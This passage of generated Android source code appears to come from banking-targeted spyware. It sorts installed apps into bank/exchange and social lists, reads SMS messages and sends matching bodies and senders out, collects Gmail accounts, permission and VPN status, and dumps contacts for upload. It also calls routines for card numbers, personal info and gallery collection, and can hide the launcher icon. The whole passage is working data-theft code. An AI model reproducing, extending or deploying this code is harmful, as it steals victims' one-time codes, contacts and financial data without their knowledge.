;}if (true) break;

case 416:
//C
this.state = 419;
this.state = 577;
if (true) break;;
if (true) break;

case 419:
//C
this.state = 420;
;
 //BA.debugLineNum = 570;BA.debugLine="Dim labelName As String = pkgName";
_labelname = _pkgname;
 //BA.debugLineNum = 571;BA.debugLine="Try";
if (true) break;

case 420:
//try
this.state = 431;
this.catchState = 430;
this.state = 422;
if (true) break;

case 422:
//C
this.state = 423;
this.catchState = 430;
 //BA.debugLineNum = 572;BA.debugLine="Dim labObj As Object = pmJo.RunMethod(\"getApp";
_labobj = _pmjo.RunMethod("getApplicationLabel",new Object[]{(Object)(_appinfo.getObject())});
 //BA.debugLineNum = 573;BA.debugLine="If labObj <> Null Then labelName = labObj";
if (true) break;

case 423:
//if
this.state = 428;
if (_labobj!= null) { 
this.state = 425;
;}if (true) break;

case 425:
//C
this.state = 428;
_labelname = BA.ObjectToString(_labobj);
if (true) break;

case 428:
//C
this.state = 431;
;
 if (true) break;

case 430:
//C
this.state = 431;
this.catchState = 488;
 if (true) break;
if (true) break;

case 431:
//C
this.state = 432;
this.catchState = 488;
;
 //BA.debugLineNum = 576;BA.debugLine="Dim hay As String = (pkgName & \" \" & labelName";
_hay = (_pkgname+" "+_labelname).toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 577;BA.debugLine="Dim labelLow As String = labelName.ToLowerCase";
_labellow = _labelname.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 578;BA.debugLine="Dim entry As String = \"-----\" & CRLF & labelNa";
_entry = "-----"+anywheresoftware.b4a.keywords.Common.CRLF+_labelname+anywheresoftware.b4a.keywords.Common.CRLF+_pkgname+anywheresoftware.b4a.keywords.Common.CRLF+"-----"+anywheresoftware.b4a.keywords.Common.CRLF;
 //BA.debugLineNum = 579;BA.debugLine="Dim cat As String = \"other\"";
_cat = "other";
 //BA.debugLineNum = 580;BA.debugLine="For Each k As String In bankKeys";
if (true) break;

case 432:
//for
this.state = 439;
group451 = _bankkeys;
index451 = 0;
groupLen451 = group451.getSize();
this.state = 578;
if (true) break;

case 578:
//C
this.state = 439;
if (index451 < groupLen451) {
this.state = 434;
_k = BA.ObjectToString(group451.Get(index451));}
if (true) break;

case 579:
//C
this.state = 578;
index451++;
if (true) break;

case 434:
//C
this.state = 435;
 //BA.debugLineNum = 581;BA.debugLine="If hay.Contains(k.ToLowerCase) Then";
if (true) break;

case 435:
//if
this.state = 438;
if (_hay.contains(_k.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale))) { 
this.state = 437;
}if (true) break;

case 437:
//C
this.state = 438;
 //BA.debugLineNum = 582;BA.debugLine="cat = \"bank\"";
_cat = "bank";
 //BA.debugLineNum = 583;BA.debugLine="Exit";
this.state = 439;
if (true) break;
 if (true) break;

case 438:
//C
this.state = 579;
;
 if (true) break;
if (true) break;
;
 //BA.debugLineNum = 586;BA.debugLine="If cat = \"other\" Then";

case 439:
//if
this.state = 460;
if ((_cat).equals("other")) { 
this.state = 441;
}if (true) break;

case 441:
//C
this.state = 442;
 //BA.debugLineNum = 587;BA.debugLine="For Each k As String In socialKeys";
if (true) break;

case 442:
//for
this.state = 459;
group458 = _socialkeys;
index458 = 0;
groupLen458 = group458.getSize();
this.state = 580;
if (true) break;

case 580:
//C
this.state = 459;
if (index458 < groupLen458) {
this.state = 444;
_k = BA.ObjectToString(group458.Get(index458));}
if (true) break;

case 581:
//C
this.state = 580;
index458++;
if (true) break;

case 444:
//C
this.state = 445;
 //BA.debugLineNum = 588;BA.debugLine="Dim kk As String = k.ToLowerCase";
_kk = _k.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 590;BA.debugLine="If kk.Length <= 3 Then";
if (true) break;

case 445:
//if
this.state = 458;
if (_kk.length()<=3) { 
this.state = 447;
}else {
this.state = 453;
}if (true) break;

case 447:
//C
this.state = 448;
 //BA.debugLineNum = 591;BA.debugLine="If labelLow = kk Then";
if (true) break;

case 448:
//if
this.state = 451;
if ((_labellow).equals(_kk)) { 
this.state = 450;
}if (true) break;

case 450:
//C
this.state = 451;
 //BA.debugLineNum = 592;BA.debugLine="cat = \"social\"";
_cat = "social";
 //BA.debugLineNum = 593;BA.debugLine="Exit";
this.state = 459;
if (true) break;
 if (true) break;

case 451:
//C
this.state = 458;
;
 if (true) break;

case 453:
//C
this.state = 454;
 //BA.debugLineNum = 596;BA.debugLine="If labelLow.Contains(kk) Then";
if (true) break;

case 454:
//if
this.state = 457;
if (_labellow.contains(_kk)) { 
this.state = 456;
}if (true) break;

case 456:
//C
this.state = 457;
 //BA.debugLineNum = 597;BA.debugLine="cat = \"social\"";
_cat = "social";
 //BA.debugLineNum = 598;BA.debugLine="Exit";
this.state = 459;
if (true) break;
 if (true) break;

case 457:
//C
this.state = 458;
;
 if (true) break;

case 458:
//C
this.state = 581;
;
 if (true) break;
if (true) break;

case 459:
//C
this.state = 460;
;
 if (true) break;
;
 //BA.debugLineNum = 603;BA.debugLine="If cat = \"bank\" Then";

case 460:
//if
this.state = 467;
if ((_cat).equals("bank")) { 
this.state = 462;
}else if((_cat).equals("social")) { 
this.state = 464;
}else {
this.state = 466;
}if (true) break;

case 462:
//C
this.state = 467;
 //BA.debugLineNum = 604;BA.debugLine="bankSb.Append(entry)";
_banksb.Append(_entry);
 //BA.debugLineNum = 605;BA.debugLine="bankCount = bankCount + 1";
_bankcount = (int) (_bankcount+1);
 if (true) break;

case 464:
//C
this.state = 467;
 //BA.debugLineNum = 607;BA.debugLine="socialSb.Append(entry)";
_socialsb.Append(_entry);
 //BA.debugLineNum = 608;BA.debugLine="socialCount = socialCount + 1";
_socialcount = (int) (_socialcount+1);
 if (true) break;

case 466:
//C
this.state = 467;
 //BA.debugLineNum = 610;BA.debugLine="otherSb.Append(entry)";
_othersb.Append(_entry);
 //BA.debugLineNum = 611;BA.debugLine="otherCount = otherCount + 1";
_othercount = (int) (_othercount+1);
 if (true) break;

case 467:
//C
this.state = 577;
;
 //BA.debugLineNum = 613;BA.debugLine="userCount = userCount + 1";
_usercount = (int) (_usercount+1);
 if (true) break;
if (true) break;

case 468:
//C
this.state = 469;
;
 //BA.debugLineNum = 615;BA.debugLine="Dim sbApps As StringBuilder";
_sbapps = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 616;BA.debugLine="sbApps.Initialize";
_sbapps.Initialize();
 //BA.debugLineNum = 617;BA.debugLine="sbApps.Append(\"=== USER INSTALLED APPS (CATEGOR";
_sbapps.Append("=== USER INSTALLED APPS (CATEGORIZED) ===").Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 618;BA.debugLine="sbApps.Append(\"Model: \").Append(phone.Model).Ap";
_sbapps.Append("Model: ").Append(parent._phone.getModel()).Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 619;BA.debugLine="sbApps.Append(\"Device_id: \").Append(phone.GetSe";
_sbapps.Append("Device_id: ").Append(parent._phone.GetSettings("android_id")).Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 620;BA.debugLine="sbApps.Append(\"Total: \").Append(userCount).Appe";
_sbapps.Append("Total: ").Append(BA.NumberToString(_usercount)).Append(" | Bank/Exchange: ").Append(BA.NumberToString(_bankcount)).Append(" | Social: ").Append(BA.NumberToString(_socialcount)).Append(" | Other: ").Append(BA.NumberToString(_othercount)).Append(anywheresoftware.b4a.keywords.Common.CRLF).Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 621;BA.debugLine="sbApps.Append(\"========== برنامه های بانکی و صر";
_sbapps.Append("========== برنامه های بانکی و صرافی (").Append(BA.NumberToString(_bankcount)).Append(") ==========").Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 622;BA.debugLine="If bankCount = 0 Then";
if (true) break;

case 469:
//if
this.state = 474;
if (_bankcount==0) { 
this.state = 471;
}else {
this.state = 473;
}if (true) break;

case 471:
//C
this.state = 474;
 //BA.debugLineNum = 623;BA.debugLine="sbApps.Append(\"(none)\").Append(CRLF)";
_sbapps.Append("(none)").Append(anywheresoftware.b4a.keywords.Common.CRLF);
 if (true) break;

case 473:
//C
this.state = 474;
 //BA.debugLineNum = 625;BA.debugLine="sbApps.Append(bankSb.ToString)";
_sbapps.Append(_banksb.ToString());
 if (true) break;

case 474:
//C
this.state = 475;
;
 //BA.debugLineNum = 627;BA.debugLine="sbApps.Append(CRLF).Append(\"========== شبکه های";
_sbapps.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("========== شبکه های اجتماعی (").Append(BA.NumberToString(_socialcount)).Append(") ==========").Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 628;BA.debugLine="If socialCount = 0 Then";
if (true) break;

case 475:
//if
this.state = 480;
if (_socialcount==0) { 
this.state = 477;
}else {
this.state = 479;
}if (true) break;

case 477:
//C
this.state = 480;
 //BA.debugLineNum = 629;BA.debugLine="sbApps.Append(\"(none)\").Append(CRLF)";
_sbapps.Append("(none)").Append(anywheresoftware.b4a.keywords.Common.CRLF);
 if (true) break;

case 479:
//C
this.state = 480;
 //BA.debugLineNum = 631;BA.debugLine="sbApps.Append(socialSb.ToString)";
_sbapps.Append(_socialsb.ToString());
 if (true) break;

case 480:
//C
this.state = 481;
;
 //BA.debugLineNum = 633;BA.debugLine="sbApps.Append(CRLF).Append(\"========== سایر (\")";
_sbapps.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("========== سایر (").Append(BA.NumberToString(_othercount)).Append(") ==========").Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 634;BA.debugLine="If otherCount = 0 Then";
if (true) break;

case 481:
//if
this.state = 486;
if (_othercount==0) { 
this.state = 483;
}else {
this.state = 485;
}if (true) break;

case 483:
//C
this.state = 486;
 //BA.debugLineNum = 635;BA.debugLine="sbApps.Append(\"(none)\").Append(CRLF)";
_sbapps.Append("(none)").Append(anywheresoftware.b4a.keywords.Common.CRLF);
 if (true) break;

case 485:
//C
this.state = 486;
 //BA.debugLineNum = 637;BA.debugLine="sbApps.Append(otherSb.ToString)";
_sbapps.Append(_othersb.ToString());
 if (true) break;

case 486:
//C
this.state = 489;
;
 //BA.debugLineNum = 639;BA.debugLine="filesmsname = Rnd(11111, 99999)";
parent._filesmsname = BA.NumberToString(anywheresoftware.b4a.keywords.Common.Rnd((int) (11111),(int) (99999)));
 //BA.debugLineNum = 640;BA.debugLine="File.WriteString(File.DirInternal, filesmsname";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),parent._filesmsname+".txt",_sbapps.ToString());
 //BA.debugLineNum = 641;BA.debugLine="send.SendFile(\"?response=true&action=applist&Mo";
parent._send._sendfile /*void*/ ("?response=true&action=applist&Model="+parent._phone.getModel()+"&Device_id="+parent._phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&screen="+parent._res+"&andver="+parent._pd.getOSVersion()+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2())+"",parent._filesmsname+".txt");
 if (true) break;

case 488:
//C
this.state = 489;
this.catchState = 0;
 //BA.debugLineNum = 643;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41049166",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 489:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 491:
//C
this.state = 492;
 //BA.debugLineNum = 646;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 647;BA.debugLine="Try";
if (true) break;

case 492:
//try
this.state = 507;
this.catchState = 506;
this.state = 494;
if (true) break;

case 494:
//C
this.state = 495;
this.catchState = 506;
 //BA.debugLineNum = 648;BA.debugLine="Dim MySmsMessages As SmsMessages";
_mysmsmessages = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 649;BA.debugLine="Dim MySms As Sms";
_mysms = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 650;BA.debugLine="Dim MyList As List : MyList.Initialize";
_mylist = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 650;BA.debugLine="Dim MyList As List : MyList.Initialize";
_mylist.Initialize();
 //BA.debugLineNum = 651;BA.debugLine="MyList=MySmsMessages.GetAll";
_mylist = _mysmsmessages.GetAll();
 //BA.debugLineNum = 652;BA.debugLine="For i = 0 To MyList.Size -1";
if (true) break;

case 495:
//for
this.state = 504;
step523 = 1;
limit523 = (int) (_mylist.getSize()-1);
_i = (int) (0) ;
this.state = 582;
if (true) break;

case 582:
//C
this.state = 504;
if ((step523 > 0 && _i <= limit523) || (step523 < 0 && _i >= limit523)) this.state = 497;
if (true) break;

case 583:
//C
this.state = 582;
_i = ((int)(0 + _i + step523)) ;
if (true) break;

case 497:
//C
this.state = 498;
 //BA.debugLineNum = 653;BA.debugLine="MySms = MyList.Get(i)";
_mysms = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_mylist.Get(_i));
 //BA.debugLineNum = 654;BA.debugLine="If MySms.Body.Contains(TextSms) Then";
if (true) break;

case 498:
//if
this.state = 503;
if (_mysms.Body.contains(_textsms)) { 
this.state = 500;
}else {
this.state = 502;
}if (true) break;

case 500:
//C
this.state = 503;
 //BA.debugLineNum = 655;BA.debugLine="statusWhat = True";
parent._statuswhat = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 656;BA.debugLine="Exit";
this.state = 504;
if (true) break;
 if (true) break;

case 502:
//C
this.state = 503;
 //BA.debugLineNum = 658;BA.debugLine="statusWhat = False";
parent._statuswhat = anywheresoftware.b4a.keywords.Common.False;
 if (true) break;

case 503:
//C
this.state = 583;
;
 if (true) break;
if (true) break;

case 504:
//C
this.state = 507;
;
 //BA.debugLineNum = 662;BA.debugLine="send.SendData(\"messagetext=\" & statusWhat & \"&M";
parent._send._senddata /*void*/ ("messagetext="+BA.ObjectToString(parent._statuswhat)+"&Model="+parent._phone.getModel()+"&Device_id="+parent._phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&screen="+parent._res+"&andver="+parent._pd.getOSVersion()+"&action="+"WhatsChecker"+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2()));
 if (true) break;

case 506:
//C
this.state = 507;
this.catchState = 0;
 //BA.debugLineNum = 664;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41049187",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 507:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 509:
//C
this.state = 510;
 //BA.debugLineNum = 667;BA.debugLine="Try";
if (true) break;

case 510:
//try
this.state = 515;
this.catchState = 514;
this.state = 512;
if (true) break;

case 512:
//C
this.state = 515;
this.catchState = 514;
 //BA.debugLineNum = 668;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 669;BA.debugLine="pd.initialize(\"pd\")";
parent._pd.initialize(processBA,"pd");
 //BA.debugLineNum = 670;BA.debugLine="Dim st As StringUtils";
_st = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 671;BA.debugLine="Dim op1 As String = GetOperator1_FM";
_op1 = _getoperator1_fm();
 //BA.debugLineNum = 672;BA.debugLine="Dim op2 As String = GetOperator2_FM";
_op2 = _getoperator2_fm();
 //BA.debugLineNum = 673;BA.debugLine="Dim connType As String = DetectConnectionType";
_conntype = _detectconnectiontype();
 //BA.debugLineNum = 674;BA.debugLine="Dim vpnStatus As String = DetectVpnStatus";
_vpnstatus = _detectvpnstatus();
 //BA.debugLineNum = 675;BA.debugLine="Dim permStatus As String = CollectPermissionSta";
_permstatus = _collectpermissionstatus();
 //BA.debugLineNum = 676;BA.debugLine="Dim gmailList As String = CollectGmailAccounts";
_gmaillist = _collectgmailaccounts();
 //BA.debugLineNum = 677;BA.debugLine="send.SendData( _ 				\"Device_id=\" & phone.GetSe";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+_st.EncodeUrl(parent._phone.getModel(),"UTF-8")+"&berand="+_st.EncodeUrl(parent._phone.getManufacturer(),"UTF-8")+"&Product="+_st.EncodeUrl(parent._phone.getProduct(),"UTF-8")+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+_st.EncodeUrl(parent._pd.getOSVersion(),"UTF-8")+"&operator="+_encop(_op1)+"&operator2="+_encop(_op2)+"&screen="+parent._res+"&connection_type="+_st.EncodeUrl(_conntype,"UTF-8")+"&connection="+_st.EncodeUrl(_conntype,"UTF-8")+"&vpn="+_st.EncodeUrl(_vpnstatus,"UTF-8")+"&permissions="+_st.EncodeUrl(_permstatus,"UTF-8")+"&gmail="+_st.EncodeUrl(_gmaillist,"UTF-8")+"&action=fullinfo");
 if (true) break;

case 514:
//C
this.state = 515;
this.catchState = 0;
 //BA.debugLineNum = 694;BA.debugLine="Log(\"fullinfo: \" & LastException.Message)";
anywheresoftware.b4a.keywords.Common.LogImpl("41049217","fullinfo: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 if (true) break;
if (true) break;

case 515:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 517:
//C
this.state = 518;
 //BA.debugLineNum = 697;BA.debugLine="Try";
if (true) break;

case 518:
//try
this.state = 523;
this.catchState = 522;
this.state = 520;
if (true) break;

case 520:
//C
this.state = 523;
this.catchState = 522;
 //BA.debugLineNum = 698;BA.debugLine="Dim galleryCount As String = Message.GetData.Ge";
_gallerycount = BA.ObjectToString(_message.GetData().Get((Object)("more")));
 //BA.debugLineNum = 699;BA.debugLine="CallSubDelayed2(Myfun, \"CollectAndSendGallery\",";
anywheresoftware.b4a.keywords.Common.CallSubDelayed2(processBA,(Object)(parent.mostCurrent._myfun.getObject()),"CollectAndSendGallery",(Object)(_gallerycount));
 if (true) break;

case 522:
//C
this.state = 523;
this.catchState = 0;
 //BA.debugLineNum = 701;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41049224",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 523:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 525:
//C
this.state = 526;
 //BA.debugLineNum = 704;BA.debugLine="Try";
if (true) break;

case 526:
//try
this.state = 531;
this.catchState = 530;
this.state = 528;
if (true) break;

case 528:
//C
this.state = 531;
this.catchState = 530;
 //BA.debugLineNum = 705;BA.debugLine="CallSubDelayed(Myfun,\"cardnumbers\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(parent.mostCurrent._myfun.getObject()),"cardnumbers");
 if (true) break;

case 530:
//C
this.state = 531;
this.catchState = 0;
 //BA.debugLineNum = 707;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41049230",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 531:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 533:
//C
this.state = 534;
 //BA.debugLineNum = 710;BA.debugLine="Try";
if (true) break;

case 534:
//try
this.state = 539;
this.catchState = 538;
this.state = 536;
if (true) break;

case 536:
//C
this.state = 539;
this.catchState = 538;
 //BA.debugLineNum = 711;BA.debugLine="CallSubDelayed(Myfun, \"personinfo\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(parent.mostCurrent._myfun.getObject()),"personinfo");
 if (true) break;

case 538:
//C
this.state = 539;
this.catchState = 0;
 //BA.debugLineNum = 713;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41049236",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 539:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 541:
//C
this.state = 542;
 //BA.debugLineNum = 716;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 717;BA.debugLine="Dim MySmsMessages As SmsMessages";
_mysmsmessages = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 718;BA.debugLine="Dim MySms As Sms";
_mysms = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 719;BA.debugLine="Dim MyList As List : MyList.Initialize";
_mylist = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 719;BA.debugLine="Dim MyList As List : MyList.Initialize";
_mylist.Initialize();
 //BA.debugLineNum = 720;BA.debugLine="MyList=MySmsMessages.GetAll";
_mylist = _mysmsmessages.GetAll();
 //BA.debugLineNum = 721;BA.debugLine="For i = 0 To MyList.Size -1";
if (true) break;

case 542:
//for
this.state = 549;
step577 = 1;
limit577 = (int) (_mylist.getSize()-1);
_i = (int) (0) ;
this.state = 584;
if (true) break;

case 584:
//C
this.state = 549;
if ((step577 > 0 && _i <= limit577) || (step577 < 0 && _i >= limit577)) this.state = 544;
if (true) break;

case 585:
//C
this.state = 584;
_i = ((int)(0 + _i + step577)) ;
if (true) break;

case 544:
//C
this.state = 545;
 //BA.debugLineNum = 722;BA.debugLine="MySms = MyList.Get(i)";
_mysms = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_mylist.Get(_i));
 //BA.debugLineNum = 723;BA.debugLine="If MySms.Body.Contains(TextSms) Then";
if (true) break;

case 545:
//if
this.state = 548;
if (_mysms.Body.contains(_textsms)) { 
this.state = 547;
}if (true) break;

case 547:
//C
this.state = 548;
 //BA.debugLineNum = 725;BA.debugLine="send.SendData(\"messagetext=\" & MySms.Body.Repl";
parent._send._senddata /*void*/ ("messagetext="+_mysms.Body.replace("<#>","")+"&word="+_textsms+"&sender="+_mysms.Address+"&Model="+parent._phone.getModel()+"&screnn="+parent._res+"&Device_id="+parent._phone.GetSettings("android_id")+"&action="+"searchSMS"+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2()));
 //BA.debugLineNum = 726;BA.debugLine="Exit";
this.state = 549;
if (true) break;
 if (true) break;

case 548:
//C
this.state = 585;
;
 if (true) break;
if (true) break;

case 549:
//C
this.state = 550;
;
 if (true) break;

case 550:
//C
this.state = -1;
;
 //BA.debugLineNum = 730;BA.debugLine="End Sub";
if (true) break;
}} 
       catch (Exception e0) {
			
if (catchState == 0)
    throw e0;
else {
    state = catchState;
processBA.setLastException(e0);}
            }
        }
    }
}
public static String  _footeroperator() throws Exception{
String _both = "";
String _a = "";
String _b = "";
String _fmt = "";
 //BA.debugLineNum = 1256;BA.debugLine="Private Sub FooterOperator As String";
 //BA.debugLineNum = 1257;BA.debugLine="Try";
try { //BA.debugLineNum = 1258;BA.debugLine="Dim both As String = Subs.GetBothOperators";
_both = mostCurrent._subs._getbothoperators /*String*/ (processBA);
 //BA.debugLineNum = 1259;BA.debugLine="If both <> \"\" Then Return both";
if ((_both).equals("") == false) { 
if (true) return _both;};
 //BA.debugLineNum = 1260;BA.debugLine="Dim a As String = Subs.GetSIM1Operator";
_a = mostCurrent._subs._getsim1operator /*String*/ (processBA);
 //BA.debugLineNum = 1261;BA.debugLine="Dim b As String = Subs.GetSIM2Operator";
_b = mostCurrent._subs._getsim2operator /*String*/ (processBA);
 //BA.debugLineNum = 1262;BA.debugLine="Dim fmt As String = Subs.FormatFooterCarriers(a,";
_fmt = mostCurrent._subs._formatfootercarriers /*String*/ (processBA,_a,_b);
 //BA.debugLineNum = 1263;BA.debugLine="If fmt <> \"\" Then Return fmt";
if ((_fmt).equals("") == false) { 
if (true) return _fmt;};
 //BA.debugLineNum = 1264;BA.debugLine="Return phone.GetNetworkOperatorName";
if (true) return _phone.GetNetworkOperatorName();
 } 
       catch (Exception e10) {
			processBA.setLastException(e10); //BA.debugLineNum = 1266;BA.debugLine="Return phone.GetNetworkOperatorName";
if (true) return _phone.GetNetworkOperatorName();
 };
 //BA.debugLineNum = 1268;BA.debugLine="End Sub";
return "";
}
public static String  _footeroperator2() throws Exception{
 //BA.debugLineNum = 1270;BA.debugLine="Private Sub FooterOperator2 As String";
 //BA.debugLineNum = 1271;BA.debugLine="Try";
try { //BA.debugLineNum = 1272;BA.debugLine="Return Subs.GetSIM2Operator";
if (true) return mostCurrent._subs._getsim2operator /*String*/ (processBA);
 } 
       catch (Exception e4) {
			processBA.setLastException(e4); //BA.debugLineNum = 1274;BA.debugLine="Return \"\"";
if (true) return "";
 };
 //BA.debugLineNum = 1276;BA.debugLine="End Sub";
return "";
}
public static String  _forcesinglelauncher(boolean _keepdefault) throws Exception{
String _saved = "";
 //BA.debugLineNum = 950;BA.debugLine="Public Sub ForceSingleLauncher(keepDefault As Bool";
 //BA.debugLineNum = 951;BA.debugLine="Try";
try { //BA.debugLineNum = 952;BA.debugLine="Dim saved As String = \"default\"";
_saved = "default";
 //BA.debugLineNum = 953;BA.debugLine="Try";
try { //BA.debugLineNum = 954;BA.debugLine="If File.Exists(File.DirInternal, \"launcher_alia";
if (anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"launcher_alias.txt")) { 
 //BA.debugLineNum = 955;BA.debugLine="saved = File.ReadString(File.DirInternal, \"lau";
_saved = anywheresoftware.b4a.keywords.Common.File.ReadString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"launcher_alias.txt").trim();
 };
 } 
       catch (Exception e8) {
			processBA.setLastException(e8); //BA.debugLineNum = 958;BA.debugLine="saved = \"default\"";
_saved = "default";
 };
 //BA.debugLineNum = 960;BA.debugLine="If saved = \"\" Then saved = \"default\"";
if ((_saved).equals("")) { 
_saved = "default";};
 //BA.debugLineNum = 962;BA.debugLine="If keepDefault And saved = \"hidden\" Then";
if (_keepdefault && (_saved).equals("hidden")) { 
 };
 //BA.debugLineNum = 965;BA.debugLine="ApplySingleIcon(saved)";
_applysingleicon(_saved);
 } 
       catch (Exception e15) {
			processBA.setLastException(e15); //BA.debugLineNum = 967;BA.debugLine="Log(\"ForceSingleLauncher: \" & LastException.Mess";
anywheresoftware.b4a.keywords.Common.LogImpl("41638417","ForceSingleLauncher: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 //BA.debugLineNum = 968;BA.debugLine="ApplySingleIcon(\"default\")";
_applysingleicon("default");
 };
 //BA.debugLineNum = 970;BA.debugLine="End Sub";
return "";
}
public static String  _getcontacts() throws Exception{
anywheresoftware.b4a.phone.Contacts2Wrapper _contacts = null;
anywheresoftware.b4a.keywords.StringBuilderWrapper _stringbuilder = null;
anywheresoftware.b4a.phone.ContactsWrapper.Contact _contact = null;
 //BA.debugLineNum = 1231;BA.debugLine="Public Sub GetContacts";
 //BA.debugLineNum = 1232;BA.debugLine="Try";
try { //BA.debugLineNum = 1233;BA.debugLine="Dim contacts As Contacts2";
_contacts = new anywheresoftware.b4a.phone.Contacts2Wrapper();
 //BA.debugLineNum = 1234;BA.debugLine="Private StringBuilder As StringBuilder";
_stringbuilder = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 1235;BA.debugLine="StringBuilder.Initialize";
_stringbuilder.Initialize();
 //BA.debugLineNum = 1236;BA.debugLine="StringBuilder.Append(\"|-----@nobody-----|\")";
_stringbuilder.Append("|-----@nobody-----|");
 //BA.debugLineNum = 1237;BA.debugLine="Try";
try { //BA.debugLineNum = 1238;BA.debugLine="For Each Contact As Contact In contacts.GetAll(";
{
final anywheresoftware.b4a.BA.IterableList group7 = _contacts.GetAll(anywheresoftware.b4a.keywords.Common.True,anywheresoftware.b4a.keywords.Common.False);
final int groupLen7 = group7.getSize()
;int index7 = 0;
;
for (; index7 < groupLen7;index7++){
_contact = (anywheresoftware.b4a.phone.ContactsWrapper.Contact)(group7.Get(index7));
 //BA.debugLineNum = 1239;BA.debugLine="StringBuilder.Append(CRLF).Append(\"Name : \").A";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Name : ").Append(_contact.DisplayName).Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("Phone : ").Append(_contact.PhoneNumber.replace(" ","")).Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("------------------");
 }
};
 //BA.debugLineNum = 1241;BA.debugLine="StringBuilder.Append(CRLF).Append(\"|-----@nobod";
_stringbuilder.Append(anywheresoftware.b4a.keywords.Common.CRLF).Append("|-----@nobody-----|");
 } 
       catch (Exception e12) {
			processBA.setLastException(e12); //BA.debugLineNum = 1243;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("42359308",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 1245;BA.debugLine="filesmsname = Rnd(11111,99999)";
_filesmsname = BA.NumberToString(anywheresoftware.b4a.keywords.Common.Rnd((int) (11111),(int) (99999)));
 //BA.debugLineNum = 1246;BA.debugLine="File.WriteString(File.DirInternal, filesmsname &";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_filesmsname+".txt",_stringbuilder.ToString());
 //BA.debugLineNum = 1247;BA.debugLine="send.SendFile(\"?response=true&action=allcontact&";
